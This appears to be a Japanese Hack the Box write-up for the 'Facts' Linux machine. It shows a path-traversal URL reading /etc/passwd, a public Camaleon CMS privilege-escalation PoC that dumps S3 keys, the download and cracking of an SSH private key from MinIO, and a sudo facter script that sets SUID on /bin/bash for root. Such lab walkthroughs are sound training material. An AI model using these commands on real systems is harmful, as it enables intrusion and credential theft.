# Facts
### 基本情報
- **Hack the Box**
- **OS:Linux**
- **難易度:Easy**

---
## 列挙
### 1. ポートスキャン(nmap)
```bash
sudo nmap -sC -sV -p- 10.129.25.7
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-04-07 22:14 JST
Nmap scan report for 10.129.25.7
Host is up (0.20s latency).
Not shown: 65532 closed tcp ports (reset)
PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 9.9p1 Ubuntu 3ubuntu3.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 4d:d7:b2:8c:d4:df:57:9c:a4:2f:df:c6:e3:01:29:89 (ECDSA)
|_  256 a3:ad:6b:2f:4a:bf:6f:48:ac:81:b9:45:3f:de:fb:87 (ED25519)
80/tcp    open  http    nginx 1.26.3 (Ubuntu)
|_http-title: Did not follow redirect to http://facts.htb/
|_http-server-header: nginx/1.26.3 (Ubuntu)
54321/tcp open  unknown
| fingerprint-strings: 
|   GenericLines, Help, Kerberos, RTSPRequest, SSLSessionReq, TLSSessionReq, TerminalServerCookie: 
|     HTTP/1.1 400 Bad Request
|     Content-Type: text/plain; charset=utf-8
|     Connection: close
|     Request
|   GetRequest: 
|     HTTP/1.0 400 Bad Request
|     Accept-Ranges: bytes
|     Content-Length: 276
|     Content-Type: application/xml
|     Server: MinIO
|     Strict-Transport-Security: max-age=31536000; includeSubDomains
|     Vary: Origin
|     X-Amz-Id-2: dd9025bab4ad464b049177c95eb6ebf374d3b3fd1af9251148b658df7ac2e3e8
|     X-Amz-Request-Id: 18A416BDBFEEA5C5
|     X-Content-Type-Options: nosniff
|     X-Xss-Protection: 1; mode=block
|     Date: Tue, 07 Apr 2026 13:39:17 GMT
|     <?xml version="1.0" encoding="UTF-8"?>
|     <Error><Code>InvalidRequest</Code><Message>Invalid Request (invalid argument)</Message><Resource>/</Resource><RequestId>18A416BDBFEEA5C5</RequestId><HostId>dd9025bab4ad464b049177c95eb6ebf374d3b3fd1af9251148b658df7ac2e3e8</HostId></Error>
|   HTTPOptions: 
|     HTTP/1.0 200 OK
|     Vary: Origin
|     Date: Tue, 07 Apr 2026 13:39:17 GMT
|_    Content-Length: 0
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port54321-TCP:V=7.94SVN%I=7%D=4/7%Time=69D508FF%P=x86_64-pc-linux-gnu%r
SF:(GenericLines,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nContent-Type:\x
SF:20text/plain;\x20charset=utf-8\r\nConnection:\x20close\r\n\r\n400\x20Ba
SF:d\x20Request")%r(GetRequest,2B0,"HTTP/1\.0\x20400\x20Bad\x20Request\r\n
SF:Accept-Ranges:\x20bytes\r\nContent-Length:\x20276\r\nContent-Type:\x20a
SF:pplication/xml\r\nServer:\x20MinIO\r\nStrict-Transport-Security:\x20max
SF:-age=31536000;\x20includeSubDomains\r\nVary:\x20Origin\r\nX-Amz-Id-2:\x
SF:20dd9025bab4ad464b049177c95eb6ebf374d3b3fd1af9251148b658df7ac2e3e8\r\nX
SF:-Amz-Request-Id:\x2018A416BDBFEEA5C5\r\nX-Content-Type-Options:\x20nosn
SF:iff\r\nX-Xss-Protection:\x201;\x20mode=block\r\nDate:\x20Tue,\x2007\x20
SF:Apr\x202026\x2013:39:17\x20GMT\r\n\r\n<\?xml\x20version=\"1\.0\"\x20enc
SF:oding=\"UTF-8\"\?>\n<Error><Code>InvalidRequest</Code><Message>Invalid\
SF:x20Request\x20\(invalid\x20argument\)</Message><Resource>/</Resource><R
SF:equestId>18A416BDBFEEA5C5</RequestId><HostId>dd9025bab4ad464b049177c95e
SF:b6ebf374d3b3fd1af9251148b658df7ac2e3e8</HostId></Error>")%r(HTTPOptions
SF:,59,"HTTP/1\.0\x20200\x20OK\r\nVary:\x20Origin\r\nDate:\x20Tue,\x2007\x
SF:20Apr\x202026\x2013:39:17\x20GMT\r\nContent-Length:\x200\r\n\r\n")%r(RT
SF:SPRequest,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nContent-Type:\x20te
SF:xt/plain;\x20charset=utf-8\r\nConnection:\x20close\r\n\r\n400\x20Bad\x2
SF:0Request")%r(Help,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nContent-Typ
SF:e:\x20text/plain;\x20charset=utf-8\r\nConnection:\x20close\r\n\r\n400\x
SF:20Bad\x20Request")%r(SSLSessionReq,67,"HTTP/1\.1\x20400\x20Bad\x20Reque
SF:st\r\nContent-Type:\x20text/plain;\x20charset=utf-8\r\nConnection:\x20c
SF:lose\r\n\r\n400\x20Bad\x20Request")%r(TerminalServerCookie,67,"HTTP/1\.
SF:1\x20400\x20Bad\x20Request\r\nContent-Type:\x20text/plain;\x20charset=u
SF:tf-8\r\nConnection:\x20close\r\n\r\n400\x20Bad\x20Request")%r(TLSSessio
SF:nReq,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nContent-Type:\x20text/pl
SF:ain;\x20charset=utf-8\r\nConnection:\x20close\r\n\r\n400\x20Bad\x20Requ
SF:est")%r(Kerberos,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nContent-Type
SF::\x20text/plain;\x20charset=utf-8\r\nConnection:\x20close\r\n\r\n400\x2
SF:0Bad\x20Request");
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 1558.67 seconds

```
3つのtcpポートが開いている．`/etc/hosts`に`10.129.25.7 facts.htb`を追加．

### 2. gobuster
ブラウザで`http://facts.htb`にアクセスしたが特に何もない．
`gobuster`でディレクトリを列挙．
```bash
gobuster dir -h http://facts.htb -w /usr/share/seclist/Discovery/Web-contents/common.txt
```
`admin`というディレクトリを見つけた．

![](./images/image1.png)

Create an accountで適当に作ってみる．

![](./images/image2.png)
![](./images/image3.png)

Camaleon CMS 2.9.0で動いていることが分かった．
[CVE-2026-1776](https://nvd.nist.gov/vuln/detail/CVE-2026-1776)があり，パストラバーサルの脆弱性がある．また，[CVE-2026-2304](https://nvd.nist.gov/vuln/detail/CVE-2025-2304)がヒット．権限昇格の脆弱性がある．

## 侵入
### 1. パストラバーサルの脆弱性 (ユーザー名の入手)
download_private_file機能で発生するそう．過去にも同様の脆弱性[CVE-2024-46987](https://nvd.nist.gov/vuln/detail/CVE-2024-46987)があった．これにはPoCがあり，コードを見ると`admin/media/download_private_file`を参照していることが分かった．

```
http://facts.htb/admin/media/download_private_file?file=../../../../../../../../../../etc/passwd
```
にアクセスすると`passwd`をダウンロードできた．

![](images/image9.png)

```bash
$ cat passwd
...
trivia:x:1000:1000:facts.htb:/home/trivia:/bin/bash
william:x:1001:1001::/home/william:/bin/bash
```
`tricia`と`william`の2人のユーザーがいることが分かった．
### 2. 権限昇格 (パスワードの入手)
対象マシンのWebポートで稼働している「Camaleon CMS Version 2.9.0」には，認証済みのユーザーがプロフィール更新機能などを悪用し，自身の権限を管理者に昇格できてしまう脆弱性（マスアサインメントの不備など）が存在する．

[PoC](https://github.com/Alien0ne/CVE-2025-2304)があったので，`exploit.py`を使用し，事前に取得・作成したアカウント情報を渡して攻撃を実行した．
```bash 
python exploit.py -u http://facts.htb -U a -P a
```

![](./images/image5.png)

パスワードが`test`に変更するコードが含まれているので，`a:test`で再度ログイン．
admin権限を得ることができた．

![](./images/image4.png)

また，以下を実行して，S3設定の抽出を行った．
```bash
$python exploit.py -u http://facts.htb -U a -P test -e
[+]Camaleon CMS Version 2.9.0 PRIVILEGE ESCALATION (Authenticated)
[+]Login confirmed
   User ID: 5
   Current User Role: admin
[+]Loading PPRIVILEGE ESCALATION
   User ID: 5
   Updated User Role: admin
[+]Extracting S3 Credentials
   s3 access key: AKIA781C318F1DE8375B
   s3 secret key: bUCzmgDGYBihIql+zyf9avy1f3WKmKgWVPvz+aD/
   s3 endpoint: http://localhost:54321
[+]Reverting User Role
```

抽出したクレデンシャルを用いてS3ストレージの内容を調査するため，攻撃端末に `awscli` ツールを導入し，プロファイルの設定を行った．

通常，AWS CLIは正規のクラウドサービスとの通信を前提としているが，今回のように `s3 endpoint` が明示されている場合は，接続先をターゲットマシン（`facts.htb`）に差し替えることで，内部ストレージに対して直接コマンドを投入することが可能になる．

以下のコマンドを実行し，対話形式で抽出済みのアクセスキーおよびシークレットキーを入力した．
```bash
$aws configure
AWS Access Key ID [None]: AKIA781C318F1DE8375B
AWS Secret Access Key [None]: bUCzmgDGYBihIql+zyf9avy1f3WKmKgWVPvz+aD/
Default region name [None]:
Default output format [None]: 
```
この設定により，以後のコマンド実行時に毎回長い認証キーを入力する手間を省き，`--endpoint-url` オプションを付与するだけでバケットの内容を自由に列挙・取得できる準備が整った．

ここの情報を入手しているので，権限昇格できれば手動でキーを確認できる．

![alt text](images/image8.png)

#### S3ストレージの探索と機密情報の特定
ターゲットマシン内で稼働しているS3互換ストレージ（MinIO等）の調査を開始した．まず，ストレージ内に存在するバケット（最上位ディレクトリ）を列挙した．
```bash
$aws --endpoint-url http://facts.htb:54321 s3 ls
2025-09-11 21:06:52 internal
2025-09-11 21:06:52 randomfacts
```
実行結果から，`internal` および `randomfacts` という2つのバケットが確認できた．特に `internal`（内部用）という名称は，システム管理上の重要なデータが含まれている可能性が高いと考え，その中身を詳細に調査した．

バケットの直下を確認したところ，`.ssh/` ディレクトリが存在していた．
```bash
$aws --endpoint-url http://facts.htb:54321 s3 ls s3://internal/
                           PRE .bundle/
                           PRE .cache/
                           PRE .ssh/
2026-01-09 03:45:13        220 .bash_logout
2026-01-09 03:45:13       3900 .bashrc
2026-01-09 03:47:17         20 .lesshst
2026-01-09 03:47:17        807 .profile
```
次に，リモートアクセスのための認証情報を探し出すため，`.ssh/` ディレクトリの内部を列挙した．
調査の結果，SSHの公開鍵リストである `authorized_keys` と，SSH接続の身分証明書となる秘密鍵 `id_ed25519` を発見した．
```bash
$aws --endpoint-url http://facts.htb:54321 s3 ls s3://internal/.ssh/
2026-04-07 22:14:14         82 authorized_keys
2026-04-07 22:14:14        464 id_ed25519
```
最後に，cp コマンドを使用してこれらの機密ファイルをローカルの作業環境へダウンロードした．
```bash
$aws --endpoint-url http://facts.htb:54321 s3 cp s3://internal/.ssh/id_ed25519 .
download: s3://internal/.ssh/id_ed25519 to ./id_ed25519 

$aws --endpoint-url http://facts.htb:54321 s3 cp s3://internal/.ssh/authorized_keys .
download: s3://internal/.ssh/authorized_keys to ./authorized_keys 
```

![](./images/image6.png)

sshキーを解読可能なハッシュ値に変更した．
```bash 
python /usr/share/john/ssh2john.py id_ed25519 > id.hash
```

![](./images/image7.png)

johnでハッシュ値を解読
```bash
$john --wordlist=/usr/share/wordlists/rockyou.txt id.hash    
Using default input encoding: UTF-8
Loaded 1 password hash (SSH, SSH private key [RSA/DSA/EC/OPENSSH 32/64])
Cost 1 (KDF/cipher [0=MD5/AES 1=MD5/3DES 2=Bcrypt/AES]) is 2 for all loaded hashes
Cost 2 (iteration count) is 24 for all loaded hashes
Will run 8 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
dragonballz      (id_ed25519)     
1g 0:00:00:55 DONE (2026-04-07 23:51) 0.01796g/s 57.48p/s 57.48c/s 57.48C/s billy1..imissu
Use the "--show" option to display all of the cracked passwords reliably
Session completed. 
```

`dragonballz`と分かった．

### 3. sshでログイン
どの秘密鍵を使ってログインするか」を明示的に指定するために，`id_ed25519`を使用する．sshの前に，鍵の権限を設定する．
```bash
$ chmod 600 id_ed25519 
```
```bash
$ ssh -i id_ed25519 trivia@facts.htb
```

#### user flagの取得
`trivia`のフォルダには`user.txt`はなかった．`/home/william/user.txt`があることが分かり，読み取り権限もあるので，フラグを入手．

![](./images/image10.png)

## 権限昇格
### 1. 内部調査
`trivia`にroot権限で実行できるものがあった．

![](./images/image11.png)

`facter`コマンドをどのように悪用できるか調査するため，ヘルプコマンド（`/usr/bin/facter -h`）を実行し，利用可能なオプションを確認した．
```bash
$ /usr/bin/facter -h
Usage
=====

  facter [options] [query] [query] [...]

Options
=======
           [--color]                      Enable color output.
           [--no-color]                   Disable color output.
        -c [--config]                     The location of the config file.
           [--custom-dir]                 A directory to use for custom facts.
        -d [--debug]                      Enable debug output.
           [--external-dir]               A directory to use for external facts.
           [--hocon]                      Output in Hocon format.
        -j [--json]                       Output in JSON format.
        -l [--log-level]                  Set logging level. Supported levels are: none, trace, debug, info, warn, error, and fatal.
           [--no-block]                   Disable fact blocking.
           [--no-cache]                   Disable loading and refreshing facts from the cache
           [--no-custom-facts]            Disable custom facts.
           [--no-external-facts]          Disable external facts.
           [--no-ruby]                    Disable loading Ruby, facts requiring Ruby, and custom facts.
           [--trace]                      Enable backtraces for custom facts.
           [--verbose]                    Enable verbose (info) output.
           [--show-legacy]                Show legacy facts when querying all facts.
        -y [--yaml]                       Output in YAML format.
           [--strict]                     Enable more aggressive error reporting.
        -t [--timing]                     Show how much time it took to resolve each fact
           [--sequential]                 Resolve facts sequentially
           [--http-debug]                 Whether to write HTTP request and responses to stderr. This should never be used in production.
        -p [--puppet]                     Load the Puppet libraries, thus allowing Facter to load Puppet-specific facts.
        -v [--version]                    Print the version
           [--list-block-groups]          List block groups
           [--list-cache-groups]          List cache groups
        -h [--help]                       Help for all arguments
```

ヘルプの出力から，独自のファクト（スクリプト）を読み込ませるための `--custom-dir` と `--external-dir` という2つのディレクトリオプションが存在することが確認できた．

### 2. root flagの取得

```bash
$ mkdir /tmp/pwn

$ echo '#!/bin/bash' > /tmp/pwn/exploit.sh

$ echo 'chmod u+s /bin/bash' >> /tmp/pwn/exploit.sh

$ chmod +x /tmp/pwn/exploit.sh

$ sudo /usr/bin/facter -external-dir /tmp/pwn

$ /bin/bash -p
```

![](./images/image12.png)
